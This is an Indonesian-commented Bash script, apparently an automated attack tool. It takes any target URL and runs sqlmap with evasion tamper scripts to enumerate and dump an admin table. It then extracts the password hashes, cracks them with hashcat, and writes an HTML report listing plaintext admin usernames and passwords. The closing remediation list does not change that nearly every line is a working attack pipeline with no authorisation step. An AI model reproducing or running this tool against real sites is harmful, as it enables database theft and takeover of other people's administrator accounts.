#!/usr/bin/env bash
# ==================================================
# CAT 2.0 FULL AUTO - DUMP & CRACK ADMIN
# ==================================================

set -euo pipefail

RED='\033[0;31m'; GREEN='\033[0;32m'; CYAN='\033[0;36m'; YELLOW='\033[1;33m'; NC='\033[0m'

clear
echo -e "${CYAN}=================================================${NC}"
echo -e "${CYAN}   CAT 2.0 FULL AUTO - DUMP & CRACK ADMIN        ${NC}"
echo -e "${CYAN}=================================================${NC}"

# --- Cek Tools ---
for cmd in sqlmap hashcat john; do
  if ! command -v $cmd >/dev/null 2>&1; then
    echo -e "${RED}[!] $cmd tidak ditemukan. Install dulu!${NC}"
    exit 1
  fi
done

# --- Input Target ---
echo -e "${YELLOW}Masukkan URL Target:${NC}"; read -r TARGET_URL
echo -e "${YELLOW}Masukkan POST Data (kosongkan jika GET):${NC}"; read -r POST_DATA
echo -e "${YELLOW}Path Wordlist (contoh: /usr/share/wordlists/rockyou.txt):${NC}"; read -r WORDLIST

[[ ! -f "$WORDLIST" ]] && { echo -e "${RED}[!] Wordlist tidak ditemukan.${NC}"; exit 1; }

# --- Setup Folder ---
REPORT_DIR="report_$(date +%Y%m%d_%H%M%S)"
mkdir -p "$REPORT_DIR"
LOG_FILE="$REPORT_DIR/sqlmap_log.txt"
DUMP_CSV="$REPORT_DIR/dump_admin.csv"
CRACKED_TXT="$REPORT_DIR/passwords_cracked.txt"
HASH_TXT="$REPORT_DIR/hashes.txt"

COMMON_ARGS=(
  --level=1 --risk=1 --tamper=space2comment,between
  --delay=2 --timeout=15 --retries=2 --time-sec=10
  --threads=10 --batch --random-agent
)

# ==========================================
# FASE 1 & 2: ENUMERATION
# ==========================================
echo -e "\n${GREEN}[*] FASE 1: List Database${NC}"
FASE1=( -u "$TARGET_URL" "${COMMON_ARGS[@]}" --dbs )
[[ -n "${POST_DATA// }" ]] && FASE1+=( --data="$POST_DATA" )
sqlmap "${FASE1[@]}" -v 2 | tee -a "$LOG_FILE"

echo -ne "\n${YELLOW}[?] Masukkan nama database: ${NC}"; read -r DB_NAME

echo -e "\n${GREEN}[*] FASE 2: List Tabel${NC}"
FASE2=( -u "$TARGET_URL" "${COMMON_ARGS[@]}" -D "$DB_NAME" --tables )
[[ -n "${POST_DATA// }" ]] && FASE2+=( --data="$POST_DATA" )
sqlmap "${FASE2[@]}" -v 2 | tee -a "$LOG_FILE"

echo -ne "\n${YELLOW}[?] Masukkan nama tabel admin (contoh: users): ${NC}"; read -r TABLE_NAME

# ==========================================
# FASE 3: DUMP DATA
# ==========================================
echo -e "\n${GREEN}[*] FASE 3: Dump Data Admin${NC}"
FASE3=( -u "$TARGET_URL" "${COMMON_ARGS[@]}" -D "$DB_NAME" -T "$TABLE_NAME" --dump --where="level='admin'" )
[[ -n "${POST_DATA// }" ]] && FASE3+=( --data="$POST_DATA" )
sqlmap "${FASE3[@]}" -v 2 | tee -a "$LOG_FILE"

# Cari hasil dump SQLMap (biasanya di ~/.sqlmap/output/)
echo -e "\n${CYAN}[*] Mencari hasil dump CSV...${NC}"
SQLMAP_CSV=$(find ~/.sqlmap/output -name "${DB_NAME}_${TABLE_NAME}.csv" 2>/dev/null | head -n 1)

if [ -n "$SQLMAP_CSV" ] && [ -f "$SQLMAP_CSV" ]; then
    cp "$SQLMAP_CSV" "$DUMP_CSV"
    echo -e "${GREEN}[✓] Dump ditemukan: $DUMP_CSV${NC}"
else
    echo -e "${RED}[!] Gagal menemukan file CSV dari SQLMap.${NC}"
    exit 1
fi

# ==========================================
# FASE 4: EKSTRAKSI HASH & CRACKING
# ==========================================
echo -e "\n${GREEN}[*] FASE 4: Ekstraksi Hash Password${NC}"

# Deteksi kolom password & username (case-insensitive)
# Asumsi kolom dipisah koma (,) di CSV
HEADER=$(head -n 1 "$DUMP_CSV" | tr -d '\r')
IFS=',' read -r -a COLS <<< "$HEADER"

PASS_COL_IDX=-1
USER_COL_IDX=-1

for i in "${!COLS[@]}"; do
    col_lower=$(echo "${COLS[$i]}" | tr '[:upper:]' '[:lower:]' | tr -d '"')
    if [[ "$col_lower" == *"pass"* ]]; then PASS_COL_IDX=$i; fi
    if [[ "$col_lower" == *"user"* ]] || [[ "$col_lower" == *"email"* ]]; then USER_COL_IDX=$i; fi
done

if [ "$PASS_COL_IDX" -eq -1 ]; then
    echo -e "${RED}[!] Kolom password tidak terdeteksi di CSV. Cek manual: $DUMP_CSV${NC}"
    exit 1
fi

# Ekstrak hash & simpan
tail -n +2 "$DUMP_CSV" | awk -F',' -v idx="$((PASS_COL_IDX+1))" '{gsub(/"/, "", $idx); print $idx}' > "$HASH_TXT"

HASH_COUNT=$(wc -l < "$HASH_TXT")
echo -e "${CYAN}[*] Ditemukan $HASH_COUNT hash password.${NC}"

# Deteksi tipe hash sederhana (panjang 32 = MD5, 60 = bcrypt)
FIRST_HASH=$(head -n 1 "$HASH_TXT")
HASH_MODE=""
if [[ ${#FIRST_HASH} -eq 32 ]]; then
    HASH_MODE="0"    # MD5
    echo -e "${CYAN}[*] Tipe hash terdeteksi: MD5${NC}"
elif [[ ${#FIRST_HASH} -eq 60 ]]; then
    HASH_MODE="3200" # bcrypt
    echo -e "${CYAN}[*] Tipe hash terdeteksi: bcrypt${NC}"
else
    echo -e "${YELLOW}[!] Tipe hash tidak dikenali. Mencoba auto-detect pakai hashcat...${NC}"
fi

echo -e "\n${GREEN}[*] Memulai cracking dengan Hashcat...${NC}"
if [ -n "$HASH_MODE" ]; then
    hashcat -m "$HASH_MODE" "$HASH_TXT" "$WORDLIST" --force --potfile-path="$REPORT_DIR/hashcat.potfile" -o "$CRACKED_TXT"
else
    # Auto-detect mode
    hashcat "$HASH_TXT" "$WORDLIST" --force --potfile-path="$REPORT_DIR/hashcat.potfile" -o "$CRACKED_TXT"
fi

# ==========================================
# FASE 5: GENERATE FINAL REPORT
# ==========================================
echo -e "\n${CYAN}[*] Membuat Laporan Akhir...${NC}"
HTML_FILE="$REPORT_DIR/LAPORAN_FINAL.html"

# Gabungkan data user & password
FINAL_DATA=""
if [ -f "$CRACKED_TXT" ]; then
    while IFS=: read -r hash pass; do
        # Cari user yang punya hash ini
        USERNAME=$(awk -F',' -v h="$hash" -v uidx="$((USER_COL_IDX+1))" -v pidx="$((PASS_COL_IDX+1))" '
            {gsub(/"/, "", $uidx); gsub(/"/, "", $pidx); if ($pidx == h) print $uidx}
        ' "$DUMP_CSV" | head -n 1)
        
        if [ -n "$USERNAME" ]; then
            FINAL_DATA+="<tr><td>${USERNAME}</td><td><code>${pass}</code></td></tr>\n"
        fi
    done < "$CRACKED_TXT"
fi

# Bikin HTML
cat <<EOF > "$HTML_FILE"
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <title>Laporan Final - Data Admin Terbongkar</title>
    <style>
        body { font-family: 'Segoe UI', Arial, sans-serif; background: #1a1a2e; color: #fff; padding: 20px; }
        .container { max-width: 1000px; margin: auto; background: #16213e; padding: 30px; border-radius: 10px; border: 1px solid #0f3460; }
        h1 { color: #e94560; text-align: center; border-bottom: 2px solid #e94560; padding-bottom: 10px; }
        h2 { color: #f5a623; margin-top: 30px; }
        .alert { background: #e94560; color: white; padding: 15px; border-radius: 5px; text-align: center; font-weight: bold; margin-bottom: 20px; }
        table { width: 100%; border-collapse: collapse; margin-top: 20px; background: #0f3460; }
        th, td { padding: 12px; border: 1px solid #1a1a2e; text-align: left; }
        th { background: #e94560; color: white; text-transform: uppercase; letter-spacing: 1px; }
        tr:hover { background: #1f4287; }
        code { background: #000; padding: 2px 6px; border-radius: 3px; color: #00ff88; }
        pre { background: #000; color: #00ff88; padding: 15px; border-radius: 5px; overflow-x: auto; font-size: 12px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="alert">⚠️ CRITICAL VULNERABILITY: SQL INJECTION & WEAK PASSWORD HASHING ⚠️</div>
        <h1>Laporan Final - Data Admin Terbongkar</h1>
        
        <h2>Informasi Target</h2>
        <p><strong>URL:</strong> $TARGET_URL</p>
        <p><strong>Waktu:</strong> $(date)</p>
        <p><strong>Database:</strong> $DB_NAME</p>
        <p><strong>Tabel:</strong> $TABLE_NAME</p>

        <h2>Kredensial Admin (Berhasil Di-crack)</h2>
        <table>
            <tr><th>Username / Email</th><th>Password (Plaintext)</th></tr>
            ${FINAL_DATA:-<tr><td colspan="2">Tidak ada password yang berhasil di-crack (gunakan wordlist yang lebih besar).</td></tr>}
        </table>

        <h2>Rekomendasi Perbaikan</h2>
        <ul>
            <li><strong>Gunakan Prepared Statements / Parameterized Queries</strong> untuk menambal SQL Injection.</li>
            <li><strong>Ganti algoritma hash</strong> dari MD5/SHA1 ke <strong>Bcrypt</strong> atau <strong>Argon2</strong> dengan cost yang tinggi.</li>
            <li><strong>Terapkan Password Policy</strong> (minimal 12 karakter, kombinasi angka, simbol).</li>
            <li><strong>Rate Limiting</strong> pada halaman login untuk mencegah brute force.</li>
        </ul>
    </div>
</body>
</html>
EOF

echo -e "\n${GREEN}=================================================${NC}"
echo -e "${GREEN}[✓] FULL AUTO SELESAI!${NC}"
echo -e "${GREEN}[✓] Laporan Final: $HTML_FILE${NC}"
echo -e "${GREEN}[✓] Hash Cracked: $CRACKED_TXT${NC}"
echo -e "${GREEN}=================================================${NC}"
echo -e "${YELLOW}Buka file HTML di browser untuk lihat hasilnya.${NC}"
